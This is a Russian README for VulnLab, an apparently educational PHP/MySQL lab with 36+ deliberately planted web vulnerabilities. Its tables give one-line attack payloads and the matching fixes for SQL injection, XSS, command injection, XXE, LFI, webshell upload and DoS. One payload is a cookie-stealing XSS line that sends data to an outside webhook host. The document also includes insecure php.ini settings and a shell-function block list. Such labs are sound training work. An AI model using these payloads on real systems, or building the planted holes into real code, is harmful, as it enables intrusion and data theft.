# VulnLab

Учебно-исследовательская веб-платформа на PHP 8.1 / MySQL 8.0 / Apache 2.4, содержащая **36+ намеренно внедрённых уязвимостей** с полным покрытием OWASP Top 10. Предназначена для изучения методов эксплуатации и защиты веб-приложений в изолированной среде.

![PHP](https://img.shields.io/badge/PHP-8.1-777BB4?logo=php&logoColor=white)
![MySQL](https://img.shields.io/badge/MySQL-8.0-4479A1?logo=mysql&logoColor=white)
![Apache](https://img.shields.io/badge/Apache-2.4-D22128?logo=apache&logoColor=white)
![OSPanel](https://img.shields.io/badge/OSPanel-5-2C3E50)
![OWASP](https://img.shields.io/badge/OWASP_Top_10-10%2F10-000000)

---

## 1. Общее описание

**VulnLab** — монолитное PHP-приложение, разворачиваемое в локальной среде OSPanel 5. Каждая уязвимость изолирована в отдельном файле или эндпоинте, что позволяет эксплуатировать и устранять её независимо от остальных.

### Ключевые принципы

| Принцип | Реализация |
|---|---|
| **Изоляция уязвимостей** | Каждая уязвимость — в своём файле; фикс одной не влияет на другие |
| **Однозначность фикса** | Для каждой уязвимости существует конкретная мера защиты, дающая видимый результат |
| **Горизонтальное расширение** | Новые классы атак добавляются отдельными файлами, а не углублением существующих |
| **Стабильность среды** | Уязвимости не должны ронять приложение при штатной работе |
| **Документированность** | Все уязвимости описаны в `challenges.php` и `solutions.php` |

### Ограничения

- Работает **только** на `127.0.0.1` / `localhost`
- Содержит **два RCE** (`upload.php`, `ping.php`), **десериализацию**, **XXE**, **LFI**, **DoS-векторы**
- Не предназначен для размещения в интернете или общей сети
- Не использует Composer / внешние зависимости (всё на чистом PHP)

---

## 2. Технический стек

| Компонент | Версия | Роль |
|---|---|---|
| PHP | 8.1 | Backend, весь серверный код |
| MySQL | 8.0 | Хранение данных (9 таблиц) |
| Apache | 2.4 | Веб-сервер, `.htaccess` |
| OSPanel | 5 | Локальная среда (WAMP) |
| phpMyAdmin | любой | Управление БД |
| jQuery | 1.12.4 | Клиентский JS (намеренно устаревшая версия) |

**ОС:** Windows 10/11 (целевая). Linux — вручную через LAMP/XAMPP.

---

## 3. Архитектура

```
┌─────────────────────────────────────────────────────┐
│                    Браузер                          │
│  (HTML, CSS, jQuery 1.12.4, cookies, JS)            │
└────────────────────┬────────────────────────────────┘
                     │ HTTP
┌────────────────────▼────────────────────────────────┐
│              Apache 2.4 + .htaccess                 │
│  (mod_rewrite, ErrorDocument, защита служебных файлов)│
└────────────────────┬────────────────────────────────┘
                     │
┌────────────────────▼────────────────────────────────┐
│                  PHP 8.1                            │
│  ┌──────────────────────────────────────────────┐   │
│  │ config.php    — подключение к БД             │   │
│  │ header.php    — навигация + класс Prefs      │   │
│  │ footer.php    — закрытие <main>              │   │
│  │ style.css     — единая тема (dark)           │   │
│  └──────────────────────────────────────────────┘   │
│  ┌──────────────────────────────────────────────┐   │
│  │ 30+ страниц, сгруппированных по назначению   │   │
│  └──────────────────────────────────────────────┘   │
└────────────────────┬────────────────────────────────┘
                     │ mysqli
┌────────────────────▼────────────────────────────────┐
│                MySQL 8.0                            │
│  9 таблиц: users, comments, files, login_history,   │
│  audit_log, password_resets, products,              │
│  notifications, api_keys                            │
└─────────────────────────────────────────────────────┘
```

**Поток запроса:**

1. Браузер → Apache → `index.php` (или другая страница)
2. `index.php` → `config.php` → `mysqli` → MySQL
3. `header.php` подключается для навигации и обработки cookie `prefs`
4. HTML рендерится, `footer.php` закрывает `<main>`

---

## 4. Структура проекта

```
localhost/
│
├── ─── Ядро ───────────────────────────────────────
├── config.php              # Подключение к БД (mysqli, автоустановка)
├── header.php              # Навигация, класс Prefs (deserialization)
├── footer.php              # Закрытие <main>
├── style.css               # Единая тёмная тема
├── favicon.svg             # Иконка сайта
├── 404.php                 # Стилизованная 404
├── .htaccess               # Защита .env/.bak/.git, ErrorDocument
│
├── ─── Аутентификация ─────────────────────────────
├── index.php               # Страница входа
├── auth.php                # Обработка логина (#1, #24)
├── register.php            # Регистрация (#13)
├── logout.php
├── password_reset.php      # Сброс пароля (#31)
├── fixation.php            # Сессия без regenerate (#32)
│
├── ─── Основной функционал ────────────────────────
├── dashboard.php           # Кабинет с плитками
├── profile.php             # Профиль (#5, #9, #15)
├── search.php              # Поиск (#2)
├── comments.php            # Лента комментариев (#3, #4)
├── upload.php              # Загрузка файлов (#6)
├── ping.php                # Ping-утилита (#7)
├── admin.php               # Админ-панель (#8, #28)
│
├── ─── Сетевые и файловые ─────────────────────────
├── fetch.php               # Импорт по URL (#10)
├── view.php                # Просмотр страниц (#11)
├── import.php              # Импорт XML (#12)
├── webhook.php             # POST-запросы по URL (#33)
├── redirect.php            # Редирект (#14)
├── widget.php              # Подгрузка JS (#22)
├── dom.php                 # DOM-страница (#19)
├── clickjack.php           # Форма без X-Frame-Options (#33)
│
├── ─── Бизнес-логика ──────────────────────────────
├── shop.php                # Магазин (#27, #35)
├── notify.php              # Сообщения админу (#28)
├── export_csv.php          # Экспорт CSV (#29)
├── api.php                 # REST API (#21, #30)
│
├── ─── DoS ────────────────────────────────────────
├── heavy.php               # Тяжёлые вычисления (#20, #26)
├── db_slow.php             # Исчерпание соединений MySQL
├── amplify.php             # Самоусиление через cURL
│
├── ─── Информационные ─────────────────────────────
├── info.php                # Security-отчёт (#17)
├── info_raw.php            # phpinfo() (#17)
├── about.php               # Версии компонентов (#18)
│
├── ─── Инструменты ────────────────────────────────
├── challenges.php          # Карта заданий с прогрессом
├── solutions.php           # Эталонные фиксы (admin)
├── reset.php               # Сброс среды
├── test_all.php            # Регрессионные тесты
├── check_ini.php           # Проверка php.ini
├── setup.php               # Одноразовая установка БД
│
├── ─── Данные и артефакты ─────────────────────────
├── install.sql             # Схема БД + начальные данные
├── leak.txt                # «Утёкшая база» (#23)
├── backup.sql              # Утечка дампа (#17)
├── .env                    # Утечка секретов (#17)
├── composer.json           # Зависимости (#25)
├── robots.txt              # Разведка
├── sitemap.xml             # Разведка
├── .git/                   # Фейковый репозиторий
│
├── ─── Подключаемые ───────────────────────────────
├── pages/
│   ├── about.php           # Для view.php
│   └── help.php            # Для view.php
└── uploads/                # Загруженные файлы (создаётся)
```

---

## 5. База данных

**БД:** `vulnlab` · **Кодировка:** `utf8mb4` · **Движок:** InnoDB

### Таблицы

| Таблица | Назначение | Связанные уязвимости |
|---|---|---|
| `users` | Пользователи (10 записей) | #1, #5, #9, #13, #23, #24 |
| `comments` | Комментарии | #3, #4 |
| `files` | Метаданные загрузок | #6 |
| `login_history` | Лог попыток входа | #24 |
| `audit_log` | Действия пользователей | #27, #35 |
| `password_resets` | Токены сброса пароля | #31, #34 |
| `products` | Товары магазина (3 записи) | #27, #35 |
| `notifications` | Сообщения админу | #28 |
| `api_keys` | API-ключи (2 записи) | #30 |

### Начальные данные

- **10 пользователей:** `admin`, `alice`, `bob` + `carol`…`ivan` (из `leak.txt`)
- **3 товара** в `products`
- **2 API-ключа** в `api_keys`
- **3 комментария** в `comments`

**Пароли хранятся в открытом виде** — это уязвимость #9 (Plaintext Password), а не ошибка.

---

## 6. Реализованные уязвимости

### 6.1 Инъекции (A03)

| # | Файл | Класс | Payload | Мера защиты |
|---|---|---|---|---|
| 1 | `auth.php` | SQLi login bypass | `admin' -- ` | `prepare`/`bind_param` |
| 2 | `search.php?q=` | Reflected XSS | `<script>alert(1)</script>` | `htmlspecialchars($q, ENT_QUOTES)` |
| 3 | `comments.php` | Stored XSS | `<img src=x onerror=alert(1)>` | Экранирование при выводе |
| 4 | `comments.php` | SQLi INSERT | `'),('x') -- ` | `prepare`/`bind_param` |
| 7 | `ping.php?host=` | Command Injection | `127.0.0.1 & whoami` | `escapeshellarg`, `filter_var` |
| 12 | `import.php` | XXE | `<!DOCTYPE foo [<!ENTITY x SYSTEM "file:///C:/Windows/win.ini">]><data>&x;</data>` | `libxml_disable_entity_loader`, без `LIBXML_NOENT` |
| 19 | `dom.php#` | DOM XSS | `#<img src=x onerror=alert(1)>` | `textContent` / DOMPurify |
| 28 | `notify.php` → `admin.php` | Blind XSS | `<script>new Image().src='https://webhook.site/X?c='+document.cookie</script>` | Экранирование в `admin.php` |
| 29 | `export_csv.php` | CSV/Formula Injection | `name = "=cmd\|' /C calc'!A1"` | Экранирование `=`, `+`, `-`, `@` |

### 6.2 Контроль доступа (A01)

| # | Файл | Класс | Payload | Мера защиты |
|---|---|---|---|---|
| 5 | `profile.php?id=` | IDOR | `?id=1` под alice | Сверка с `$_SESSION['user_id']` |
| 8 | `admin.php` | Broken Access Control | Прямой заход под `alice` | `if ($_SESSION['role'] !== 'admin')` |
| 13 | `register.php` | Mass Assignment | Скрытое поле `<input name="role" value="admin">` | Whitelist полей |
| 14 | `redirect.php?to=` | Open Redirect | `?to=https://evil.com` | Whitelist домена |
| 15 | `profile.php` POST | CSRF | Форма с чужого домена | CSRF-токен |
| 33 | `clickjack.php` | Clickjacking | `<iframe src="...">` | `X-Frame-Options: DENY` |

### 6.3 Аутентификация и сессии (A07)

| # | Файл | Класс | Payload | Мера защиты |
|---|---|---|---|---|
| 9 | `profile.php`, `admin.php` | Plaintext passwords | Открыть профиль | `password_hash`/`password_verify` |
| 16 | `header.php` (cookie `prefs`) | Deserialization | `base64(O:5:"Prefs":...sourceFile=config.php)` | `allowed_classes => false` |
| 23 | `leak.txt` | Credential stuffing | Цикл по `leak.txt` | Не хранить пароли открыто |
| 24 | `auth.php` | Brute-force | 100 попыток подряд | Rate limit, lockout |
| 31 | `password_reset.php` | Weak reset token | `md5(id+time)` | `random_bytes(32)` |
| 32 | `fixation.php` | Session fixation | `?PHPSESSID=known` | `session_regenerate_id(true)` |

### 6.4 SSRF, LFI, файлы (A10, A01)

| # | Файл | Класс | Payload | Мера защиты |
|---|---|---|---|---|
| 6 | `upload.php` | Unrestricted Upload → RCE | `shell.php` → `/uploads/shell.php?cmd=whoami` | Whitelist, `finfo_file`, `.htaccess` |
| 10 | `fetch.php?url=` | SSRF | `?url=file:///C:/Windows/win.ini` | Whitelist домена |
| 11 | `view.php?page=` | LFI | `?page=php://filter/convert.base64-encode/resource=config.php` | Whitelist страниц |
| 33 | `webhook.php` | SSRF POST | `?url=http://localhost:8080/phpmyadmin` | Whitelist |

### 6.5 Конфигурация и компоненты (A05, A06)

| # | Файл | Класс | Payload | Мера защиты |
|---|---|---|---|---|
| 17 | `info.php`, `info_raw.php` | phpinfo без авторизации | Прямой доступ | `display_errors=Off`, авторизация |
| 18 | `about.php` | Устаревшие версии | Таблица версий | Обновление компонентов |
| 25 | `composer.json` | Уязвимые зависимости | `composer audit` | `composer.lock`, обновление |
| — | `robots.txt`, `backup.sql`, `.env`, `.git/`, `.bak` | Утечки через файлы | Прямой доступ | `.htaccess`, удаление из web-root |
| 22 | `widget.php?src=` | Supply chain / JSONP | `?src=https://evil.com/x.js` | SRI, CSP, whitelist |

### 6.6 Бизнес-логика (A04)

| # | Файл | Класс | Payload | Мера защиты |
|---|---|---|---|---|
| 27 | `shop.php` | Negative quantity | `qty=-5` | `if ($qty < 1 \|\| $qty > $stock)` |
| 35 | `shop.php` | Race condition | 10 одновременных `qty=1` при stock=5 | `SELECT ... FOR UPDATE` |
| 34 | `password_reset.php` | Host Header Injection | `Host: evil.com` | Хардкод домена |
| 30 | `api.php?key=` | API key leak | `sk_admin_...` из `backup.sql` | Привязка к сессии |

### 6.7 DoS (A04)

| # | Файл | Вектор | Payload | Мера защиты |
|---|---|---|---|---|
| 20 | `heavy.php?mode=memory` | Memory exhaustion | 4–5 вкладок одновременно | `memory_limit=128M` |
| 21 | `api.php` | No throttling | 500 запросов/сек | `mod_ratelimit` |
| 26 | `heavy.php?mode=redos` | ReDoS | `/^(a+)+$/` на 30 символах | `pcre.backtrack_limit` |
| — | `db_slow.php` | DB connection exhaustion | 200 соединений | `max_user_connections` |
| — | `amplify.php` | Self-amplification | 1 запрос → 100 подзапросов | `MaxRequestWorkers` |
| — | `slowloris.py` | Slowloris (внешний) | 200 медленных сокетов | `mod_reqtimeout` |

### 6.8 Сводка по OWASP Top 10

| Категория | Покрытие | Кол-во уязвимостей |
|---|---|---|
| A01 Broken Access Control | ✅ полное | 6 |
| A02 Cryptographic Failures | ⚠️ частично | 3 |
| A03 Injection | ✅ полное | 9 |
| A04 Insecure Design | ⚠️ частично | 7 |
| A05 Security Misconfiguration | ✅ полное | 5 |
| A06 Vulnerable Components | ✅ полное | 3 |
| A07 Auth Failures | ✅ полное | 6 |
| A08 Integrity Failures | ✅ полное | 3 |
| A09 Logging Failures | ⚠️ частично | — |
| A10 SSRF | ✅ полное | 2 |

---

## 7. Инструменты проекта

### 7.1 `challenges.php` — карта заданий

- Список всех 36+ уязвимостей с описанием
- Чекбоксы «пройдено» (сессия)
- Хинты раскрываются через `<details>`
- Для неотмеченных заданий `solutions.php` скрывает фикс

### 7.2 `solutions.php` — эталонные фиксы

- Доступ только для `admin`
- Для каждой уязвимости: описание, уязвимый код, безопасный код, объяснение
- Фильтры: по OWASP-категории, сложности, поиск
- Экспорт в Markdown

### 7.3 `reset.php` — сброс среды

**Пароль:** `RESET_VULNLAB`

**Действия:**
1. Пересоздаёт БД из `install.sql`
2. Очищает `uploads/`
3. Удаляет `C:\hacked.txt`
4. Уничтожает сессию

**Доступ:** только с `127.0.0.1` / `::1`

### 7.4 `test_all.php` — регрессионные тесты

- 11 автотестов через `curl`
- Автоопределение порта (`$_SERVER['SERVER_PORT']`)
- Использует `127.0.0.1` (обход IPv6-проблемы)
- Логинится `alice` перед тестами

**Результаты:**

| Значок | Значение |
|---|---|
| ✅ | Уязвимость воспроизводится |
| ❌ | Уязвимость устранена (сломана) |
| ⚠️ | Тест пропущен (нет логина) |
| 💥 | Ошибка PHP |

### 7.5 `check_ini.php` — проверка `php.ini`

- Сравнивает текущие настройки с ожидаемыми
- Показывает таблицу «параметр / сейчас / ожидается / OK»
- **Удалить после проверки** — раскрывает настройки

### 7.6 `setup.php` — одноразовая установка

- Создаёт БД `vulnlab` из `install.sql`
- **Удалить после первого запуска**

---

## 8. Конфигурация `php.ini`

Путь: `OSPanel\modules\php\PHP-8.1\php.ini`

### 8.1 Настройки для эксплуатации уязвимостей

Эти значения **необходимы** для работы уязвимостей; при их изменении часть атак перестанет воспроизводиться.

```ini
display_errors = On
display_startup_errors = On
error_reporting = E_ALL
expose_php = On
allow_url_fopen = On
disable_functions =
session.cookie_httponly = Off
session.cookie_secure = Off
session.cookie_samesite = "None"
session.use_strict_mode = Off
mysqli_report = MYSQLI_REPORT_ERROR | MYSQLI_REPORT_STRICT
```

### 8.2 Настройки стабильности среды

Обеспечивают предсказуемое поведение страниц `heavy.php`, `memory`, `ping`, `upload`.

```ini
file_uploads = On
upload_max_filesize = 10M
post_max_size = 12M
max_file_uploads = 20
max_execution_time = 120
max_input_time = 120
memory_limit = 512M
pcre.backtrack_limit = 1000000
pcre.recursion_limit = 100000
default_socket_timeout = 5
max_input_vars = 1000
max_input_nesting_level = 64
log_errors = On
error_log = "C:/Users/iai/Desktop/OBBWP/OSPanel/domains/localhost/php_errors.log"
date.timezone = Europe/Moscow
opcache.enable = 1
session.gc_maxlifetime = 1440
```

### 8.3 Настройки для этапа защиты

Применяются **вместо** блока 8.1 при переходе к этапу «защита». Каждая опция закрывает одну или несколько уязвимостей.

```ini
display_errors = Off
expose_php = Off
allow_url_include = Off
disable_functions = system,exec,passthru,shell_exec,proc_open,popen,pcntl_exec
session.cookie_httponly = On
session.cookie_samesite = "Strict"
session.use_strict_mode = On
open_basedir = "C:/Users/iai/Desktop/OBBWP/OSPanel/domains/localhost"
upload_max_filesize = 2M
post_max_size = 4M
```

⚠️ `session.cookie_secure = On` несовместим с HTTP. Включать только после перехода на HTTPS.

---

## 9. `.htaccess`

Файл в корне проекта защищает служебные файлы и задаёт 404-страницу:

```apache
# Защита служебных файлов
<FilesMatch "\.(env|bak|sql|log|ini|sh|git|swp|old|orig|md)$">
    Require all denied
</FilesMatch>

# Защита .git
RedirectMatch 404 /\.git

# Запрет листинга директорий
Options -Indexes

# Стилизованная 404
ErrorDocument 404 /404.php
```

**Что защищает:** `.env`, `.bak`, `*.sql`, `*.md`, `.git/`, `backup.sql`, `config.php.bak`.

**Что не защищает** (намеренно): `leak.txt`, `robots.txt`, `sitemap.xml` — они должны быть доступны для разведки.

---

## 10. Жизненный цикл среды

### 10.1 Развёртывание

```
1. Копировать папку в OSPanel\domains\localhost\
2. Запустить OSPanel
3. Открыть http://localhost/setup.php (создать БД)
4. Удалить setup.php
5. Применить php.ini (блок 8.1 + 8.2)
6. Перезапустить OSPanel
7. http://localhost/check_ini.php — все ✓
8. http://localhost/test_all.php — все ✅
```

### 10.2 Сброс между сессиями

```
http://localhost/reset.php → пароль RESET_VULNLAB
```

### 10.3 Восстановление после DoS

**OSPanel:**
```
Трей → Перезапустить сервер
```

**Аварийно (PowerShell):**
```powershell
Get-Process httpd,php-cgi,mysqld -ErrorAction SilentlyContinue | Stop-Process -Force
```

**MySQL (при «Too many connections»):**
```sql
SHOW PROCESSLIST;
KILL <id>;
```

### 10.4 Полный сброс

```
Трей OSPanel → Выход
Ctrl+Shift+Esc → закрыть httpd.exe, mysqld.exe, php-cgi.exe
Запустить OSPanel
http://localhost/reset.php
```

---

## 11. Диагностика

### 11.1 Типовые ошибки

| Ошибка | Причина | Решение |
|---|---|---|
| `Unknown database 'vulnlab'` | БД не создана | `setup.php` или `install.sql` |
| `Table 'vulnlab.X' doesn't exist` | Миграция не применена | `reset.php` |
| `Duplicate entry for key 'username'` | Логин занят | Другой логин или `reset.php` |
| `Trying to access array offset on null` | `fetch_assoc()` вернул `null` | `$row['key'] ?? ''` |
| `htmlspecialchars(): Passing null` | PHP 8.1 deprecation | `htmlspecialchars($x ?? '')` |
| `file_get_contents(): Connection refused` | `localhost` → IPv6 | Использовать `127.0.0.1` |
| `unexpected token "elseif"` | `elseif` вне `if` | Все `elseif` до `endif` |
| Apache не отвечает | DoS через `heavy.php` | Перезапуск OSPanel |
| MySQL «Too many connections» | `db_slow.php` | `KILL` через консоль |

### 11.2 Уязвимость не воспроизводится

Проверить по порядку:

1. `check_ini.php` — все ✓?
2. `disable_functions` пуст? (для `ping.php`)
3. `allow_url_fopen = On`? (для `fetch.php`)
4. `session.cookie_httponly = Off`? (для XSS-кражи cookie)
5. `mysqli_report = MYSQLI_REPORT_STRICT`? (для реалистичных ошибок)
6. Не применён ли фикс из `solutions.php`?
7. `test_all.php` — какой именно тест ❌?

### 11.3 Blind XSS не срабатывает

Проверить в `admin.php` строку:

```php
<td><?= $r['content'] /* без htmlspecialchars */ ?></td>
```

Если добавлен `htmlspecialchars` — уязвимость устранена (это и есть мера защиты).

---

## 12. Ограничения проекта

### 12.1 Что реализовано

- Все 10 категорий OWASP Top 10
- Все основные классы веб-атак (инъекции, доступ, аутентификация, SSRF, LFI, десериализация, бизнес-логика, DoS)
- Полная документация в `challenges.php` / `solutions.php`

### 12.2 Что не реализовано

| Класс | Причина |
|---|---|
| HTTP Request Smuggling | Требует прокси (nginx+Apache), в OSPanel нет |
| Web Cache Poisoning | Нет кэширующего прокси |
| Subdomain Takeover | Нет DNS-контроля |
| OAuth misconfiguration | Нет OAuth-провайдера |
| GraphQL injection | Нет GraphQL |
| WebSocket injection | Нет WebSocket |
| LDAP / NoSQL / XPath injection | Нет соответствующих БД |
| Настоящий MitM (ARP-спуфинг) | Только отдельная ВМ + Wireshark |
| Настоящий DDoS (ботнет) | Только изолированная сеть |

### 12.3 Технические ограничения

- **Только Windows** (ориентация на OSPanel)
- **Только HTTP** (HTTPS не настроен по умолчанию)
- **Один сайт на одном домене** (без мультитenancy)
- **Нет Composer** (все зависимости — вручную)

---

## 13. Безопасность

### 13.1 Обязательные требования

- Сайт доступен **только** с `127.0.0.1` / `::1`
- OSPanel **не** выставлен в LAN через `0.0.0.0`
- В брандмауэре Windows разрешён только `localhost`
- `reset.php` защищён паролем `RESET_VULNLAB` (сменить для продакшена)

### 13.2 Рекомендации

- Использовать **изолированную ВМ** с снапшотом (особенно для `upload.php`, `ping.php`, deserialization)
- После каждой сессии: `reset.php` + очистка cookie `prefs`
- Не публиковать скриншоты с реальными IP, путями, паролями

### 13.3 Запрещено

- ❌ Публиковать сайт в интернете
- ❌ Использовать пароли из `leak.txt` на реальных сервисах
- ❌ Запускать `heavy.php` / `db_slow.php` / `amplify.php` без готовности к деградации
- ❌ Выполнять через `ping.php` деструктивные команды (`del`, `format`, `rm -rf`)

---

## 14. Changelog

### v1.0

- **36+ уязвимостей** по всем 10 категориям OWASP Top 10
- **30+ файлов** страниц, **9 таблиц** БД
- **6 инструментов:** `reset.php`, `challenges.php`, `solutions.php`, `test_all.php`, `check_ini.php`, `setup.php`
- **Документация:** карта уязвимостей, php.ini (3 блока), troubleshooting, `.htaccess`
- **Дизайн:** тёмная тема, адаптивность, `favicon.svg`, `404.php`
- **Артефакты разведки:** `robots.txt`, `sitemap.xml`, `leak.txt`, `backup.sql`, `.env`, `.git/`, `composer.json`

---

## 15. Лицензия

Учебно-исследовательский проект. Свободно используется в образовательных целях. Автор не несёт ответственности за использование вне учебной среды.

---

## 16. Ссылки

- [OWASP Top 10](https://owasp.org/Top10/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [CWE Database](https://cwe.mitre.org/)
- [NVD — CVE Search](https://nvd.nist.gov/)
- [OSPanel](https://ospanel.io/)